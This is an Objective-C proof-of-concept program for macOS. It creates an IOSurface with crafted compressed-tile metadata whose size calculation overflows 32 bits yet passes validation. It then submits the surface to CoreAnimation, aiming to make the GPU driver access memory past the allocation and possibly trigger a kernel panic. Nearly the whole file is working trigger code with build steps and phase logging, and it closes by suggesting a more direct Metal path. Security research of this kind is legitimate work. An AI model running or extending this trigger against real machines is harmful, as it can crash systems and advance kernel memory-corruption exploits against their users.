/*
 * IOSurface GPU Trigger PoC
 * =========================
 *
 * Creates an overflow IOSurface (undersized allocation with huge tile metadata)
 * and submits it to CoreAnimation for compositing, which triggers the GPU driver
 * to process the tile metadata and potentially access memory past the allocation.
 *
 * Build (macOS):
 *   clang -O2 -framework IOSurface -framework CoreFoundation \
 *         -framework QuartzCore -framework CoreGraphics \
 *         -framework AppKit -framework Foundation \
 *         -o iosurface_gpu_trigger iosurface_gpu_trigger.m
 *
 * This is authorized security research on owned devices.
 */

#import <Foundation/Foundation.h>
#import <IOSurface/IOSurface.h>
#import <CoreFoundation/CoreFoundation.h>
#import <QuartzCore/QuartzCore.h>
#import <AppKit/AppKit.h>
#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <setjmp.h>

static FILE *g_logfile = NULL;

static void rlog(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stdout, fmt, ap);
    va_end(ap);
    fflush(stdout);
    if (g_logfile) {
        va_start(ap, fmt);
        vfprintf(g_logfile, fmt, ap);
        va_end(ap);
        fflush(g_logfile);
    }
}

static IOSurfaceRef createOverflowSurface(void) {
    /*
     * Test A values: tilesW=65536, tilesH=65537, bpt=1, footprint=65536
     * 32-bit product: (65536 * 65537) & 0xFFFFFFFF = 0x10000 = 65536
     * 64-bit product: 4,295,032,832
     * Footprint 65536 >= 65536 → passes validation
     */
    NSDictionary *props = @{
        @"IOSurfaceWidth":  @(64),
        @"IOSurfaceHeight": @(64),
        @"IOSurfaceBytesPerElement": @(4),
        @"IOSurfacePixelFormat": @(0x42475241), // BGRA
        @"IOSurfaceSliceCount": @(2),
        @"IOSurfacePlaneInfo": @[@{
            @"IOSurfacePlaneWidth": @(64),
            @"IOSurfacePlaneHeight": @(64),
            @"IOSurfacePlaneBytesPerRow": @(256),
            @"IOSurfacePlaneOffset": @(0),
            @"IOSurfacePlaneSize": @(16384),
            @"IOSurfacePlaneBytesPerElement": @(4),
            @"IOSurfacePlaneWidthInCompressedTiles": @(65536),
            @"IOSurfacePlaneHeightInCompressedTiles": @(65537),
            @"IOSurfacePlaneBytesPerTileData": @(1),
            @"IOSurfacePlaneDataRegionBytesPerSlice": @(65536),
            @"IOSurfacePlaneCompressedTileWidth": @(64),
            @"IOSurfacePlaneCompressedTileHeight": @(64),
            @"IOSurfacePlaneCompressedTileDataRegionOffset": @(0),
        }],
    };

    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    return surf;
}

static IOSurfaceRef createNormalSurface(void) {
    NSDictionary *props = @{
        @"IOSurfaceWidth":  @(64),
        @"IOSurfaceHeight": @(64),
        @"IOSurfaceBytesPerElement": @(4),
        @"IOSurfacePixelFormat": @(0x42475241),
    };
    return IOSurfaceCreate((__bridge CFDictionaryRef)props);
}

@interface TriggerWindow : NSWindow
@end

@implementation TriggerWindow
@end

@interface AppDelegate : NSObject <NSApplicationDelegate>
@property (strong) NSWindow *window;
@end

@implementation AppDelegate

- (void)applicationDidFinishLaunching:(NSNotification *)notification {
    rlog("[*] Application launched\n");

    // Phase 1: Create control surface
    rlog("[*] Phase 1: Creating control surface...\n");
    IOSurfaceRef normalSurf = createNormalSurface();
    if (!normalSurf) {
        rlog("[!] Failed to create normal surface\n");
        return;
    }
    rlog("[+] Normal surface created: id=%u alloc=%zu\n",
         IOSurfaceGetID(normalSurf), IOSurfaceGetAllocSize(normalSurf));

    // Phase 2: Create overflow surface
    rlog("[*] Phase 2: Creating overflow surface...\n");
    IOSurfaceRef overflowSurf = createOverflowSurface();
    if (!overflowSurf) {
        rlog("[!] Failed to create overflow surface\n");
        CFRelease(normalSurf);
        return;
    }
    rlog("[+] Overflow surface created: id=%u alloc=%zu\n",
         IOSurfaceGetID(overflowSurf), IOSurfaceGetAllocSize(overflowSurf));

    // Phase 3: Create window and display normal surface first
    rlog("[*] Phase 3: Creating window...\n");
    NSRect frame = NSMakeRect(100, 100, 128, 128);
    self.window = [[TriggerWindow alloc]
        initWithContentRect:frame
        styleMask:(NSWindowStyleMaskTitled | NSWindowStyleMaskClosable)
        backing:NSBackingStoreBuffered
        defer:NO];
    [self.window setTitle:@"IOSurface GPU Trigger"];

    NSView *contentView = self.window.contentView;

    // First display normal surface as control
    CALayer *controlLayer = [CALayer layer];
    controlLayer.frame = CGRectMake(0, 0, 64, 64);
    controlLayer.contents = (__bridge id)normalSurf;
    [contentView.layer addSublayer:controlLayer];

    [self.window makeKeyAndOrderFront:nil];
    rlog("[+] Window displayed with control surface\n");

    // Phase 4: After a short delay, swap in the overflow surface
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        rlog("[*] Phase 4: Submitting overflow surface to compositor...\n");
        rlog("[*] WARNING: This may trigger a kernel panic if the GPU driver\n");
        rlog("[*]          trusts the tile metadata for DMA sizing.\n");

        CALayer *overflowLayer = [CALayer layer];
        overflowLayer.frame = CGRectMake(64, 0, 64, 64);
        overflowLayer.contents = (__bridge id)overflowSurf;
        [contentView.layer addSublayer:overflowLayer];

        // Force a compositing pass
        [CATransaction flush];
        rlog("[+] Overflow surface submitted to compositor\n");

        // Phase 5: Try to force GPU to actually read tile data
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
            rlog("[*] Phase 5: Forcing redraw with opacity animation...\n");

            [CATransaction begin];
            [CATransaction setAnimationDuration:0.5];
            overflowLayer.opacity = 0.5;
            [CATransaction commit];

            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
                [CATransaction begin];
                [CATransaction setAnimationDuration:0.5];
                overflowLayer.opacity = 1.0;
                [CATransaction commit];

                rlog("[*] Phase 5 complete - opacity animation triggered\n");
                rlog("[*] If we're still alive, the compositor handled the surface safely.\n");
                rlog("[*] Checking surface state...\n");

                // Phase 6: Try IOSurfaceLock on overflow surface
                rlog("[*] Phase 6: Locking overflow surface for CPU access...\n");
                kern_return_t kr = IOSurfaceLock(overflowSurf, kIOSurfaceLockReadOnly, NULL);
                rlog("[*] Lock result: 0x%x\n", kr);

                if (kr == 0) {
                    void *base = IOSurfaceGetBaseAddress(overflowSurf);
                    size_t allocSz = IOSurfaceGetAllocSize(overflowSurf);
                    rlog("[+] Base: %p, allocSize: %zu\n", base, allocSz);
                    IOSurfaceUnlock(overflowSurf, kIOSurfaceLockReadOnly, NULL);
                }

                rlog("\n=== RESULT ===\n");
                rlog("If we reached here without panic, possible outcomes:\n");
                rlog("  1. Compositor didn't process compressed tiles (skipped)\n");
                rlog("  2. GPU driver bounds-checked against allocSize\n");
                rlog("  3. Surface was treated as non-tiled by compositor\n");
                rlog("Next: Try CIImage/Metal path for more direct GPU access.\n");

                CFRelease(normalSurf);
                CFRelease(overflowSurf);
            });
        });
    });
}

@end

int main(int argc, char *argv[]) {
    setbuf(stdout, NULL);
    setbuf(stderr, NULL);

    g_logfile = fopen("/tmp/gpu_trigger_log.txt", "w");
    if (g_logfile) setbuf(g_logfile, NULL);

    rlog("=== IOSurface GPU Trigger PoC ===\n");
    rlog("=== %s ===\n", __DATE__);

    @autoreleasepool {
        NSApplication *app = [NSApplication sharedApplication];
        [app setActivationPolicy:NSApplicationActivationPolicyRegular];
        AppDelegate *delegate = [[AppDelegate alloc] init];
        app.delegate = delegate;
        [app run];
    }

    if (g_logfile) fclose(g_logfile);
    return 0;
}
